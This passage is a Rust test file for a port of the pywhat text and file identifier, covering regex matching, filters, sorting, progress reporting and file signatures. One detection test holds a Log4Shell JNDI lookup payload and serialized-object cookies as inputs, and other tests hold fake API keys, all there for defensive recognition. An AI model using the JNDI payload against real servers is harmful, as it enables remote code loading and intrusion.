//! Identification of texts, files and directories, like tests/test_identifier.py, with the
//! file locations of tests/test_directory_locations.py, the literal directory names of
//! tests/test_literal_directory.py and the long file signatures of
//! tests/test_magic_numbers.py. Python's `identify(text, only_text=False)` is
//! `identify_inputs(&[text], ...)` here.

use pywhat::{Filter, Identifier};

const DOGECOIN: &str = "Dogecoin (DOGE) Wallet Address";
const THM: &str = "TryHackMe Flag Format";

fn names(found: &[pywhat::Match]) -> Vec<&str> {
    found.iter().map(|m| m.regex.name.as_str()).collect()
}

fn boundaryless() -> Identifier {
    Identifier::default().with_boundaryless_filter(Filter::default())
}

#[test]
fn identifier_works() {
    let found = Identifier::default().identify("DANHz6EQVoWyZ9rER56DwTXHWUxfkv9k2o");
    assert!(found[0].regex.name.contains(DOGECOIN));
}

#[test]
fn only_text() {
    // A path is text to identify()
    assert!(Identifier::default().identify("fixtures/file").is_empty());
    let found = Identifier::default().identify("THM{7281j}}");
    assert!(found[0].regex.name.contains(THM));
}

#[test]
fn boundaryless_mode() {
    let found = boundaryless().identify("127.0.0.1abrakadabra");
    assert!(found[0]
        .regex
        .name
        .contains("Internet Protocol (IP) Address Version 4"));
    let media = Filter::new(Some(&["Media"]), &[], 0.1, 1.0).unwrap();
    let found = Identifier::default()
        .with_boundaryless_filter(media)
        .identify("127.0.0.1abrakadabra");
    assert!(found.is_empty());
}

#[test]
fn finditer() {
    let found = boundaryless().identify("anon@random.org dad@gmail.com");
    assert!(found[2].matched.contains("anon@random.org"));
    assert!(found[3].matched.contains("dad@gmail.com"));
}

/// Whether `identifier` finds `matched` in `text` as `name`.
fn finds(identifier: &Identifier, text: &str, name: &str, matched: &str) -> bool {
    identifier
        .identify(text)
        .iter()
        .any(|m| m.regex.name == name && m.matched == matched)
}

#[test]
fn boundaryless_gf_regexes() {
    let cases: &[(&str, &str, &str)] = &[
        (
            "GET /?q=${jndi:ldap://example.com/a} HTTP/1.1\" 200",
            "Log4Shell (Log4j JNDI Lookup) Payload",
            "${jndi:ldap://example.com/a}",
        ),
        (
            concat!("databaseURL: 'ht", "tps://pywhat-test.firebaseio.com',"),
            "Firebase Realtime Database URL",
            concat!("ht", "tps://pywhat-test.firebaseio.com"),
        ),
        (
            "Cookie: session=rO0ABXQABWhlbGxv; path=/",
            "Base64 Encoded Java Serialized Object",
            "rO0ABXQABWhlbGxv",
        ),
        (
            concat!("aws_access_key_id = AK", "IAIOSFODNN7EXAMPLE\n"),
            "Amazon Web Services Access Key",
            concat!("AK", "IAIOSFODNN7EXAMPLE"),
        ),
        (
            "ingress allowed from 10.0.0.0/8 only",
            "Internet Protocol (IP) Address Version 4 CIDR Block",
            "10.0.0.0/8",
        ),
        (
            "Cookie: data=a:1:{s:4:\"user\";O:8:\"stdClass\":1:{s:2:\"id\";i:42;}}; path=/",
            "PHP Serialized Object",
            "a:1:{s:4:\"user\";O:8:\"stdClass\":1:{s:2:\"id\";i:42;}}",
        ),
    ];
    for &(text, name, matched) in cases {
        assert!(
            finds(&boundaryless(), text, name, matched),
            "{name}: {text}"
        );
    }
}

#[test]
fn boundaryless_api_keys() {
    // Fake keys (issue #150), in parts so that secret scanners don't take them for leaked
    // secrets
    let cases: &[(&str, &str, &str)] = &[
    (concat!("export HEROKU_API_KEY=HR", "KU-AALJCYR7SRzPkj9_BGqhi1jAI1J5P4WfD6ITENvdVydAPCnNcAlrMMahHrTo\n"), "Heroku API Key", concat!("HR", "KU-AALJCYR7SRzPkj9_BGqhi1jAI1J5P4WfD6ITENvdVydAPCnNcAlrMMahHrTo")),
    (concat!("curl -H \"Authorization: Bearer ya", "29.a0AfB_byfLQXnuxmo4jJw5b1DLHqxdP8CwXJ78_tGZYMHDRWe_6_VfvZg_vzY2QqHmPsoBi909Souesk7Vw-0DYwLc8n8CIlyk5JBcyaTBMbkVg1KhiJAXCRkqhSg4Za7hRDI8vkniTSXfNCy8OYt8kezP4qoN2MWzboJjYi\" https://example.com"), "Google OAuth Access Key", concat!("ya", "29.a0AfB_byfLQXnuxmo4jJw5b1DLHqxdP8CwXJ78_tGZYMHDRWe_6_VfvZg_vzY2QqHmPsoBi909Souesk7Vw-0DYwLc8n8CIlyk5JBcyaTBMbkVg1KhiJAXCRkqhSg4Za7hRDI8vkniTSXfNCy8OYt8kezP4qoN2MWzboJjYi")),
    (concat!("webhook_url: \"https://contoso.we", "bhook.office.com/webhookb2/34168d63-fc00-4a39-aed7-6638ced561fc@24004b1a-572d-4787-8fbb-a28cfae0a100/IncomingWebhook/dd16669a6116418dbe5ccfdfb0ff9101/c8b3553c-a5cf-46d0-b8c1-94f0ed391ca2/V2vs6FCe1-xXO57343xJ14pSF5GIlyblrkjIePdFOFl0L\""), "Microsoft Teams Webhook", concat!("https://contoso.we", "bhook.office.com/webhookb2/34168d63-fc00-4a39-aed7-6638ced561fc@24004b1a-572d-4787-8fbb-a28cfae0a100/IncomingWebhook/dd16669a6116418dbe5ccfdfb0ff9101/c8b3553c-a5cf-46d0-b8c1-94f0ed391ca2/V2vs6FCe1-xXO57343xJ14pSF5GIlyblrkjIePdFOFl0L")),
    (concat!("STRIPE_KEY = \"sk", "_live_516KTCSv1RFuRXpVyLTLRMBtSwNI9ZfIIEJLKdtlfeXadOeBo6AfwuIetjjxxSNB9WAIGtBvN2BiBnblUT53FXVH5VakRs4y6xa\";"), "Stripe Standard API Token", concat!("sk", "_live_516KTCSv1RFuRXpVyLTLRMBtSwNI9ZfIIEJLKdtlfeXadOeBo6AfwuIetjjxxSNB9WAIGtBvN2BiBnblUT53FXVH5VakRs4y6xa")),
];
    for &(text, name, matched) in cases {
        assert!(
            finds(&boundaryless(), text, name, matched),
            "{name}: {text}"
        );
    }
}

#[test]
fn boundaryless_picatic_api_key_not_inside_longer_key() {
    let stripe: &str = concat!("sk", "_live_516KTCSv1RFuRXpVyLTLRMBtSwNI9ZfIIEJLKdtlfeXadOeBo6AfwuIetjjxxSNB9WAIGtBvN2BiBnblUT53FXVH5VakRs4y6xa");
    let found = boundaryless().identify(&format!("STRIPE_KEY = \"{stripe}\";"));
    assert!(!names(&found).contains(&"Picatic API Key"));
}

#[cfg(feature = "files")]
mod files {
    use super::*;
    use pywhat::{Found, Identified, InputOptions, Key, Processor, Progress};
    use std::path::{Path, PathBuf, MAIN_SEPARATOR as SEP};
    use std::sync::atomic::{AtomicUsize, Ordering};
    use std::sync::{Arc, Mutex};

    pub(crate) const FILES: InputOptions = InputOptions {
        only_text: false,
        include_filenames: false,
    };

    /// Python's default: every input is text, even if it is a path.
    pub(crate) const TEXT: InputOptions = InputOptions {
        only_text: true,
        include_filenames: false,
    };

    /// A directory that is removed at the end of the test.
    pub(crate) struct TempDir(pub(crate) PathBuf);

    impl TempDir {
        pub(crate) fn new(name: &str) -> TempDir {
            static COUNT: AtomicUsize = AtomicUsize::new(0);
            let path = std::env::temp_dir().join(format!(
                "pywhat-identifier-{name}-{}-{}",
                std::process::id(),
                COUNT.fetch_add(1, Ordering::SeqCst)
            ));
            std::fs::create_dir_all(&path).unwrap();
            TempDir(path)
        }

        pub(crate) fn text(&self) -> String {
            self.0.to_string_lossy().into_owned()
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    /// `path` relative to the current directory (the crate's), like `monkeypatch.chdir()`
    /// and a relative path in Python.
    pub(crate) fn relative(path: &Path) -> String {
        let here = std::env::current_dir().unwrap();
        let common = here
            .components()
            .zip(path.components())
            .take_while(|(a, b)| a == b)
            .count();
        if common == 0 {
            // On another drive (Windows): only an absolute path leads there
            return path.to_string_lossy().into_owned();
        }
        let mut relative = PathBuf::new();
        for _ in here.components().skip(common) {
            relative.push("..");
        }
        for component in path.components().skip(common) {
            relative.push(component);
        }
        relative.to_string_lossy().into_owned()
    }

    pub(crate) fn inputs(texts: &[&str]) -> Vec<String> {
        texts.iter().map(|text| text.to_string()).collect()
    }

    pub(crate) fn identify(texts: &[&str], key: Key, reverse: bool) -> Identified {
        Identifier::default().identify_inputs(&inputs(texts), FILES, key, reverse)
    }

    fn locations(identified: &Identified) -> Vec<&str> {
        identified.regexes.iter().map(|(l, _)| l.as_str()).collect()
    }

    fn matches_of<'a>(identified: &'a Identified, location: &str) -> &'a [pywhat::Match] {
        &identified
            .regexes
            .iter()
            .find(|(l, _)| l == location)
            .unwrap_or_else(|| panic!("no matches in {location}"))
            .1
    }

    fn matched(found: &[pywhat::Match]) -> Vec<&str> {
        found.iter().map(|m| m.matched.as_str()).collect()
    }

    #[test]
    fn identifier_works_on_a_file() {
        let found = identify(&["fixtures/file"], Key::None, false);
        let names = names(matches_of(&found, "file"));
        assert!(names.contains(&"Ethereum (ETH) Wallet Address"));
        assert!(names.contains(&DOGECOIN));
    }

    #[test]
    fn identifier_filtration() {
        let credentials = Filter::new(Some(&["Credentials"]), &[], 0.1, 1.0).unwrap();
        let found = Identifier::default()
            .with_filter(credentials)
            .identify_inputs(&inputs(&["fixtures/file"]), FILES, Key::None, false);
        for m in matches_of(&found, "file") {
            assert!(
                m.tags.iter().any(|t| t == "Credentials"),
                "{}",
                m.regex.name
            );
        }
        // test_identifier_filtration2: Identifiers, at least 0.6
        let identifiers = Filter::new(Some(&["Identifiers"]), &[], 0.6, 1.0).unwrap();
        let found = Identifier::default()
            .with_filter(identifiers)
            .identify_inputs(&inputs(&["fixtures/file"]), FILES, Key::None, false);
        for m in matches_of(&found, "file") {
            assert!(
                m.tags.iter().any(|t| t == "Identifiers"),
                "{}",
                m.regex.name
            );
            assert!(m.rarity >= 0.6);
        }
    }

    #[test]
    fn identifier_sorting() {
        let file = |key, reverse| identify(&["fixtures/file"], key, reverse);
        // By name
        assert!(!matches_of(&file(Key::Name, true), "file").is_empty());
        let names_of = |identified: &Identified| -> Vec<String> {
            names(matches_of(identified, "file"))
                .into_iter()
                .map(str::to_string)
                .collect()
        };
        let by_name = names_of(&file(Key::Name, false));
        assert!(by_name.windows(2).all(|pair| pair[0] <= pair[1]));
        let by_name_reversed = names_of(&file(Key::Name, true));
        assert!(by_name_reversed.windows(2).all(|pair| pair[0] >= pair[1]));
        // By rarity, the rarest first
        let rarest_first = file(Key::Rarity, true);
        let rarities: Vec<f64> = matches_of(&rarest_first, "file")
            .iter()
            .map(|m| m.rarity)
            .collect();
        assert!(rarities.windows(2).all(|pair| pair[0] >= pair[1]));
        // By the matched text
        let by_text = file(Key::Matched, false);
        let texts = matched(matches_of(&by_text, "file"));
        assert!(texts.windows(2).all(|pair| pair[0] <= pair[1]));
        let by_text = file(Key::Matched, true);
        let texts = matched(matches_of(&by_text, "file"));
        assert!(texts.windows(2).all(|pair| pair[0] >= pair[1]));
    }

    #[test]
    fn recursion() {
        let found = identify(&["fixtures"], Key::None, false);
        let locations = locations(&found);
        assert!(locations.contains(&format!("{SEP}file").as_str()));
        assert!(locations.contains(&format!("{SEP}test{SEP}file").as_str()));
    }

    #[test]
    fn identifier_sorting_directory() {
        // The matches of every file of a directory are sorted, not only the matches of the
        // last file
        let dir = TempDir::new("sorting");
        let contents = std::fs::read("fixtures/file").unwrap();
        for name in ["a", "b"] {
            std::fs::write(dir.0.join(name), &contents).unwrap();
        }
        let found = identify(&[&dir.text()], Key::Name, false);
        assert_eq!(found.regexes.len(), 2);
        for (_, matches) in &found.regexes {
            let names = names(matches);
            let mut sorted = names.clone();
            sorted.sort_unstable();
            assert_eq!(names, sorted);
        }
    }

    #[test]
    fn identifier_sorting_without_matches() {
        let found = identify(&["nothing"], Key::Name, false);
        assert_eq!(
            found.to_json(),
            r#"{"File Signatures": null, "Regexes": null}"#
        );
    }

    // Several inputs (issue #171)

    #[test]
    fn identify_inputs_single_input() {
        // A single text is identified like with identify()
        let identifier = Identifier::default();
        for text in ["THM{hello}", "nothing"] {
            let identified =
                identifier.identify_inputs(&[text.to_string()], TEXT, Key::None, false);
            let expected = identifier.identify(text);
            if expected.is_empty() {
                assert!(identified.regexes.is_empty());
            } else {
                assert_eq!(locations(&identified), ["text"]);
                assert_eq!(names(&identified.regexes[0].1), names(&expected));
            }
        }
    }

    #[test]
    fn identify_inputs_files() {
        let found = identify(&["fixtures/file", "fixtures/test/file"], Key::None, false);
        // Under their paths, as both files are called "file"
        assert_eq!(locations(&found), ["fixtures/file", "fixtures/test/file"]);
        let alone = identify(&["fixtures/file"], Key::None, false);
        assert_eq!(
            matched(matches_of(&found, "fixtures/file")),
            matched(matches_of(&alone, "file"))
        );
        assert_eq!(
            matched(matches_of(&found, "fixtures/test/file")),
            ["https://google.com"]
        );
        assert!(found.signatures.is_empty());
    }

    #[test]
    fn identify_inputs_directory_and_text() {
        let found = identify(&["fixtures", "THM{hello}"], Key::None, false);
        let mut locations = locations(&found);
        locations.sort_unstable();
        let mut expected = vec![
            format!("fixtures{SEP}file"),
            format!("fixtures{SEP}test{SEP}file"),
            "text".to_string(),
        ];
        expected.sort_unstable();
        assert_eq!(locations, expected);
        assert_eq!(matches_of(&found, "text")[0].matched, "THM{hello}");
    }

    #[test]
    fn identify_inputs_texts() {
        let found = identify(
            &["THM{hello}", "DANHz6EQVoWyZ9rER56DwTXHWUxfkv9k2o"],
            Key::None,
            false,
        );
        // The matches in every text are under "text", like in a single text
        assert_eq!(locations(&found), ["text"]);
        let names = names(matches_of(&found, "text"));
        assert!(names.contains(&THM));
        assert!(names.contains(&DOGECOIN));
    }

    #[test]
    fn identify_inputs_only_text() {
        // Like identify(), the inputs are text and not paths with only_text
        let found = Identifier::default().identify_inputs(
            &inputs(&["fixtures/file", "THM{hello}"]),
            TEXT,
            Key::None,
            false,
        );
        assert_eq!(locations(&found), ["text"]);
        assert_eq!(matched(matches_of(&found, "text")), ["THM{hello}"]);
    }

    #[test]
    fn identify_inputs_nothing_found() {
        let nothing = r#"{"File Signatures": null, "Regexes": null}"#;
        assert_eq!(
            identify(&["nothing", ""], Key::None, false).to_json(),
            nothing
        );
        assert_eq!(identify(&[], Key::None, false).to_json(), nothing);
    }

    #[test]
    fn identify_inputs_file_signatures() {
        let dir = TempDir::new("signatures");
        let image = dir.0.join("image.png");
        std::fs::write(&image, b"\x89PNG\r\n\x1a\nTHM{hello}\n").unwrap();
        let image = image.to_string_lossy().into_owned();
        let found = identify(&[&image, "fixtures/test/file"], Key::None, false);
        assert_eq!(found.signatures.len(), 1);
        assert_eq!(found.signatures[0].0, image);
        assert_eq!(found.signatures[0].1["Filename Extension"], "png");
        assert_eq!(matched(matches_of(&found, &image)), ["THM{hello}"]);
    }

    #[test]
    fn identify_inputs_sorting() {
        let found = identify(
            &["fixtures/file", "THM{hello}", "fixtures"],
            Key::Name,
            true,
        );
        for (_, matches) in &found.regexes {
            let names = names(matches);
            let mut sorted = names.clone();
            sorted.sort_unstable_by(|a, b| b.cmp(a));
            assert_eq!(names, sorted);
        }
        let found = Identifier::default().identify_inputs(
            &inputs(&["THM{b}", "THM{a}"]),
            TEXT,
            Key::Matched,
            false,
        );
        assert_eq!(matched(matches_of(&found, "text")), ["THM{a}", "THM{b}"]);
    }

    #[test]
    fn identify_inputs_processors() {
        struct FlagCounter(Arc<AtomicUsize>);
        impl Processor for FlagCounter {
            fn names(&self) -> &[&str] {
                &[THM]
            }
            fn process(&self, found: pywhat::Match) -> Option<pywhat::Match> {
                self.0.fetch_add(1, Ordering::SeqCst);
                Some(found)
            }
        }
        let count = Arc::new(AtomicUsize::new(0));
        // The processors are used for every input
        let found = Identifier::default()
            .with_processors(vec![Box::new(FlagCounter(count.clone()))])
            .identify_inputs(&inputs(&["THM{a}", "THM{b}"]), TEXT, Key::None, false);
        assert_eq!(count.load(Ordering::SeqCst), 2);
        assert_eq!(matches_of(&found, "text").len(), 2);
    }

    // Everything as soon as it is found, and the progress of a search (issue #189)

    /// What `iter_identify` finds, put together like `identify_inputs` puts it together.
    fn collect(identifier: &Identifier, inputs: &[String], options: InputOptions) -> Identified {
        let mut identified = Identified::default();
        identifier.iter_identify(
            inputs,
            options,
            &mut |found| {
                match found {
                    Found::FileSignature {
                        location,
                        signature,
                    } => identified.signatures.push((location, signature)),
                    Found::Match { location, found } => {
                        match identified.regexes.iter_mut().find(|(l, _)| *l == location) {
                            Some((_, matches)) => matches.push(found),
                            None => identified.regexes.push((location, vec![found])),
                        }
                    }
                }
                true
            },
            &mut |_, _| {},
        );
        identified
    }

    #[test]
    fn iter_identify_finds_what_identify_finds() {
        let text = TEXT;
        let with_names = InputOptions {
            only_text: false,
            include_filenames: true,
        };
        let cases: &[(&[&str], InputOptions)] = &[
            (&["THM{hello} dad@gmail.com 127.0.0.1"], text),
            (&["fixtures/file"], text),
            (&["fixtures/file"], FILES),
            (&["fixtures"], FILES),
            (&["fixtures"], with_names),
            (&["nothing"], text),
            (
                &["fixtures/file", "fixtures/test/file", "THM{hello}"],
                FILES,
            ),
            (&[], text),
        ];
        let identifier = Identifier::default();
        for &(texts, options) in cases {
            let inputs = inputs(texts);
            assert_eq!(
                collect(&identifier, &inputs, options).to_json(),
                identifier
                    .identify_inputs(&inputs, options, Key::None, false)
                    .to_json(),
                "{texts:?}"
            );
        }
    }

    #[test]
    fn iter_identify_yields_each_text_once_searched() {
        // Python yields a match as soon as its regex found it (test_iter_identify_yields_as_
        // soon_as_found, test_iter_check_yields_before_the_search_is_complete). The crate
        // gives the matches of a text once every regex has been searched for in it, as
        // fragments need the whole text: before the next text is searched, and before the
        // text is reported done
        let identifier = Identifier::default();
        let regexes = regex_count(&identifier);
        let reported: Mutex<Vec<Reported>> = Mutex::new(Vec::new());
        let mut first = None;
        identifier.iter_identify_with_progress(
            &inputs(&["THM{hello}", "THM{again}"]),
            TEXT,
            &mut |found| {
                if first.is_none() {
                    first = Some((found, reported.lock().unwrap().clone()));
                }
                true
            },
            &mut |_, _| {},
            &|p: Progress<'_>| {
                reported.lock().unwrap().push((
                    p.location.to_string(),
                    p.files_done,
                    p.files,
                    p.regexes_done,
                    p.regexes,
                    p.regex,
                ))
            },
        );
        let (found, before) = first.unwrap();
        match found {
            Found::Match { location, found } => {
                assert_eq!(
                    (location.as_str(), found.matched.as_str()),
                    ("text", "THM{hello}")
                );
            }
            other => panic!("{other:?}"),
        }
        // Every regex of the first text has started, nothing of the second one
        assert_eq!(before.len(), regexes);
        assert!(before.iter().all(|r| r.1 == 0 && r.2 == 2 && r.5.is_some()));
        assert_eq!(before.last().unwrap().3, regexes - 1);
        let reported = reported.into_inner().unwrap();
        assert_eq!(
            reported.last().unwrap(),
            &("text".to_string(), 2, 2, regexes, regexes, None)
        );
    }

    #[test]
    fn progress_of_every_regex_in_every_text() {
        // test_iter_check_progress of tests/test_regex_identifier.py: every regex, before it
        // is searched for in every text
        let every_rarity = Filter::default().with_min_rarity(0.0);
        let names: Vec<&str> = every_rarity
            .regexes()
            .iter()
            .map(|entry| entry.name.as_str())
            .collect();
        let identifier = Identifier::default().with_filter(every_rarity);
        let searched: Vec<&str> = progress(&identifier, &["a", "b"], TEXT)
            .into_iter()
            .filter_map(|r| r.5)
            .collect();
        assert_eq!(searched, [names.clone(), names].concat());
    }

    #[test]
    fn iter_identify_fragments() {
        // Whether a match is a fragment of a longer match (issue #232): the URL in the email
        // address is found first, the email address later
        let identifier = boundaryless();
        let text = "github@skerritt.blog";
        let found = collect(&identifier, &inputs(&[text]), TEXT);
        let matches = matches_of(&found, "text");
        assert_eq!(matches[0].matched, "skerritt.blog");
        assert!(matches[0].fragment);
        let email = matches.iter().find(|m| m.matched == text).unwrap();
        assert!(!email.fragment);
        assert_eq!(matched(matches), matched(&identifier.identify(text)));
    }

    #[test]
    fn iter_identify_file_signature() {
        let dir = TempDir::new("iter");
        let image = dir.0.join("image.png");
        std::fs::write(&image, b"\x89PNG\r\n\x1a\nTHM{hello}\n").unwrap();
        let mut found = Vec::new();
        Identifier::default().iter_identify(
            &[image.to_string_lossy().into_owned()],
            FILES,
            &mut |item| {
                found.push(item);
                true
            },
            &mut |_, _| {},
        );
        // The file signature first, then the matches in the file
        match &found[0] {
            Found::FileSignature {
                location,
                signature,
            } => {
                assert_eq!(location, "image.png");
                assert_eq!(signature["Filename Extension"], "png");
            }
            other => panic!("{other:?}"),
        }
        let rest: Vec<(&str, &str)> = found[1..]
            .iter()
            .map(|item| match item {
                Found::Match { location, found } => (location.as_str(), found.matched.as_str()),
                other => panic!("{other:?}"),
            })
            .collect();
        assert_eq!(rest, [("image.png", "THM{hello}")]);
    }

    /// The progress of a search, as `(location, files_done, files, regexes_done, regexes,
    /// regex)`.
    type Reported = (String, usize, usize, usize, usize, Option<&'static str>);

    fn progress(identifier: &Identifier, texts: &[&str], options: InputOptions) -> Vec<Reported> {
        let reported = Mutex::new(Vec::new());
        identifier.iter_identify_with_progress(
            &inputs(texts),
            options,
            &mut |_| true,
            &mut |_, _| {},
            &|p: Progress<'_>| {
                reported.lock().unwrap().push((
                    p.location.to_string(),
                    p.files_done,
                    p.files,
                    p.regexes_done,
                    p.regexes,
                    p.regex,
                ))
            },
        );
        reported.into_inner().unwrap()
    }

    fn regex_count(identifier: &Identifier) -> usize {
        identifier.filter().regexes().len()
    }

    #[test]
    fn identify_progress_text() {
        let identifier = Identifier::default();
        let names: Vec<&str> = identifier
            .filter()
            .regexes()
            .iter()
            .map(|entry| entry.name.as_str())
            .collect();
        let regexes = names.len();
        // Before every regex, then once the text has been searched
        let mut expected: Vec<Reported> = names
            .iter()
            .enumerate()
            .map(|(done, &name)| ("text".to_string(), 0, 1, done, regexes, Some(name)))
            .collect();
        expected.push(("text".to_string(), 1, 1, regexes, regexes, None));
        assert_eq!(progress(&identifier, &["THM{hello}"], TEXT), expected);
    }

    #[test]
    fn identify_progress_dist() {
        let ctf = Filter::new(Some(&["CTF Flag"]), &[], 0.1, 1.0).unwrap();
        let names: Vec<&str> = ctf.regexes().iter().map(|e| e.name.as_str()).collect();
        let identifier = Identifier::default().with_filter(ctf);
        let reported = progress(&identifier, &["THM{hello}"], TEXT);
        let mut regexes: Vec<Option<&str>> = reported.iter().map(|r| r.5).collect();
        regexes.sort_unstable();
        regexes.dedup();
        let mut expected: Vec<Option<&str>> = names.iter().map(|&n| Some(n)).collect();
        expected.push(None);
        expected.sort_unstable();
        assert_eq!(regexes, expected);
        assert_eq!(reported.last().unwrap().4, names.len());
    }

    #[test]
    fn identify_progress_directory() {
        let identifier = Identifier::default();
        let reported = progress(&identifier, &["fixtures"], FILES);
        let found = identifier.identify_inputs(&inputs(&["fixtures"]), FILES, Key::None, false);
        let regexes = regex_count(&identifier);
        // Per file: one call before every regex, and one once the file has been searched.
        // fixtures/file is over 4 KB, so its regexes are searched for in parallel, and the
        // end of a search while others still run is reported too: up to regexes - 1 more
        // calls, as many as the threads' timing gives.
        let small = regexes + 1;
        let large = regexes + 1..=2 * regexes;
        assert!(
            large.contains(&(reported.len() - small)),
            "{} calls for {regexes} regexes",
            reported.len()
        );
        // Once every file has been searched
        let done: Vec<&Reported> = reported.iter().filter(|r| r.5.is_none()).collect();
        assert_eq!(done.iter().map(|r| r.1).collect::<Vec<_>>(), [1, 2]);
        assert!(done
            .iter()
            .all(|r| r.2 == 2 && r.3 == regexes && r.4 == regexes));
        let mut done_locations: Vec<&str> = done.iter().map(|r| r.0.as_str()).collect();
        done_locations.sort_unstable();
        let mut found_locations = locations(&found);
        found_locations.sort_unstable();
        assert_eq!(done_locations, found_locations);
        // Before every regex in the files
        for r in reported.iter().filter(|r| r.5.is_some()) {
            assert!(r.1 == 0 || r.1 == 1);
            assert!(r.3 < r.4 && r.4 == regexes);
        }
    }

    /// What a search finds, as (kind, location, matched text or file extension).
    fn described(item: &Found) -> (&'static str, String, String) {
        match item {
            Found::Match { location, found } => ("match", location.clone(), found.matched.clone()),
            Found::FileSignature {
                location,
                signature,
            } => (
                "signature",
                location.clone(),
                signature["Filename Extension"].to_string(),
            ),
        }
    }

    #[test]
    fn search_inputs_finds_what_iter_identify_finds() {
        let identifier = Identifier::default();
        let inputs = inputs(&["fixtures", "THM{hello}", "fixtures/test/file"]);
        let mut expected = Vec::new();
        identifier.iter_identify(
            &inputs,
            FILES,
            &mut |item| {
                expected.push(described(&item));
                true
            },
            &mut |_, _| panic!("unreadable"),
        );
        let found: Vec<_> = identifier
            .search_inputs(inputs, FILES)
            .map(|item| described(&item.unwrap()))
            .collect();
        assert!(!found.is_empty());
        assert_eq!(found, expected);
    }

    #[test]
    fn search_inputs_is_lazy() {
        // A text is searched when the iterator gets to it
        let dir = TempDir::new("lazy");
        for name in ["a", "b", "c"] {
            std::fs::write(dir.0.join(name), format!("THM{{{name}}}")).unwrap();
        }
        let searched = Mutex::new(Vec::new());
        let mut search = Identifier::default()
            .search_inputs(vec![dir.text()], FILES)
            .with_progress(Box::new(|p: Progress<'_>| {
                searched.lock().unwrap().push(p.location.to_string())
            }));
        let first = described(&search.next().unwrap().unwrap());
        assert_eq!(first, ("match", format!("{SEP}a"), "THM{a}".to_string()));
        let mut locations = searched.lock().unwrap().clone();
        locations.dedup();
        assert_eq!(locations, [format!("{SEP}a")]);
        let rest: Vec<_> = search.map(|item| described(&item.unwrap()).2).collect();
        assert_eq!(rest, ["THM{b}", "THM{c}"]);
    }

    #[test]
    fn search_inputs_stops() {
        // Interactive mode's Ctrl-C: `stop` is asked before every file and regex search
        let dir = TempDir::new("stop");
        for name in ["a", "b"] {
            std::fs::write(dir.0.join(name), format!("THM{{{name}}}")).unwrap();
        }
        let files_started = AtomicUsize::new(0);
        let found: Vec<_> = Identifier::default()
            .search_inputs(vec![dir.text()], FILES)
            .with_progress(Box::new(|p: Progress<'_>| {
                if p.regex.is_none() {
                    files_started.fetch_add(1, Ordering::SeqCst);
                }
            }))
            .with_stop(Box::new(|| files_started.load(Ordering::SeqCst) >= 1))
            .map(|item| described(&item.unwrap()).2)
            .collect();
        // The first file is searched, the second never starts
        assert_eq!(found, ["THM{a}"]);
        let stopped_at_once: Vec<_> = Identifier::default()
            .search_inputs(vec![dir.text()], FILES)
            .with_stop(Box::new(|| true))
            .collect();
        assert!(stopped_at_once.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn search_inputs_reports_unreadable_files() {
        use std::os::unix::fs::PermissionsExt;
        let dir = TempDir::new("unreadable");
        let path = dir.0.join("secret");
        std::fs::write(&path, "THM{x}").unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o000)).unwrap();
        if std::fs::read(&path).is_ok() {
            return; // root reads it anyway
        }
        let path_text = path.to_string_lossy().into_owned();
        let items: Vec<_> = Identifier::default()
            .search_inputs(vec![path_text.clone(), "THM{y}".to_string()], FILES)
            .collect();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
        let unreadable = items[0].as_ref().unwrap_err();
        assert_eq!(unreadable.location, path_text);
        assert_eq!(unreadable.path, path);
        assert_eq!(
            unreadable.error.kind(),
            std::io::ErrorKind::PermissionDenied
        );
        assert_eq!(described(items[1].as_ref().unwrap()).2, "THM{y}");
    }

    #[test]
    fn progress_tells_every_regex_start_once() {
        // Over 4 KB the regexes are searched for in parallel, and the calls that report the
        // end of a search are mixed in: `started` tells the start of every regex search, once,
        // which is what Python's progress callback gets (py/src/identifier.rs)
        let identifier = Identifier::default();
        let started = Mutex::new(Vec::new());
        let text = "thm{x} 192.168.0.1 ".repeat(1000);
        identifier.iter_identify_with_progress(
            &[text],
            TEXT,
            &mut |_| true,
            &mut |_, _| {},
            &|p: Progress<'_>| {
                if let Some(name) = p.started {
                    assert_eq!(p.files_done, 0);
                    started.lock().unwrap().push(name);
                }
            },
        );
        let mut started = started.into_inner().unwrap();
        started.sort_unstable();
        let mut names: Vec<&str> = identifier
            .filter()
            .regexes()
            .iter()
            .map(|e| e.name.as_str())
            .collect();
        names.sort_unstable();
        assert_eq!(started, names);
    }

    #[test]
    fn identify_progress_texts_of_a_file() {
        // Every regex is searched for in the name of the file too
        let identifier = Identifier::default();
        let with_names = InputOptions {
            only_text: false,
            include_filenames: true,
        };
        let reported = progress(&identifier, &["fixtures/test/file"], with_names);
        let regexes = 2 * regex_count(&identifier);
        assert_eq!(reported.len(), regexes + 1);
        assert_eq!(
            reported.last().unwrap(),
            &("file".to_string(), 1, 1, regexes, regexes, None)
        );
    }

    #[test]
    fn identify_inputs_progress() {
        // The files of all inputs are searched one after another
        let identifier = Identifier::default();
        let reported = progress(
            &identifier,
            &["fixtures", "THM{hello}", "fixtures/test/file"],
            FILES,
        );
        let done: Vec<&Reported> = reported.iter().filter(|r| r.5.is_none()).collect();
        assert_eq!(
            done.iter().map(|r| (r.1, r.2)).collect::<Vec<_>>(),
            [(1, 4), (2, 4), (3, 4), (4, 4)]
        );
        assert_eq!(
            done[2..].iter().map(|r| r.0.as_str()).collect::<Vec<_>>(),
            ["text", "fixtures/test/file"]
        );
    }

    #[test]
    fn identify_progress_nothing_to_search() {
        let dir = TempDir::new("empty");
        let reported = progress(&Identifier::default(), &[&dir.text()], FILES);
        assert!(reported.is_empty());
        assert_eq!(
            identify(&[&dir.text()], Key::None, false).to_json(),
            r#"{"File Signatures": null, "Regexes": null}"#
        );
    }

    // File signatures come from the contents of a file, not from its name

    #[test]
    fn file_signature_uses_contents_not_relative_path() {
        for include_filenames in [false, true] {
            let dir = TempDir::new("hex-name");
            let name = "89504E470D0A1A0A";
            let path = dir.0.join(name);
            std::fs::write(&path, "ordinary text").unwrap();
            let options = InputOptions {
                only_text: false,
                include_filenames,
            };
            let identify = |input: String| {
                Identifier::default()
                    .identify_inputs(&[input], options, Key::None, false)
                    .to_json()
            };
            let relative = identify(relative(&path));
            assert!(relative.starts_with(r#"{"File Signatures": null"#));
            assert_eq!(relative, identify(path.to_string_lossy().into_owned()));
        }
    }

    #[test]
    fn file_signature_uses_real_header_despite_hex_filename() {
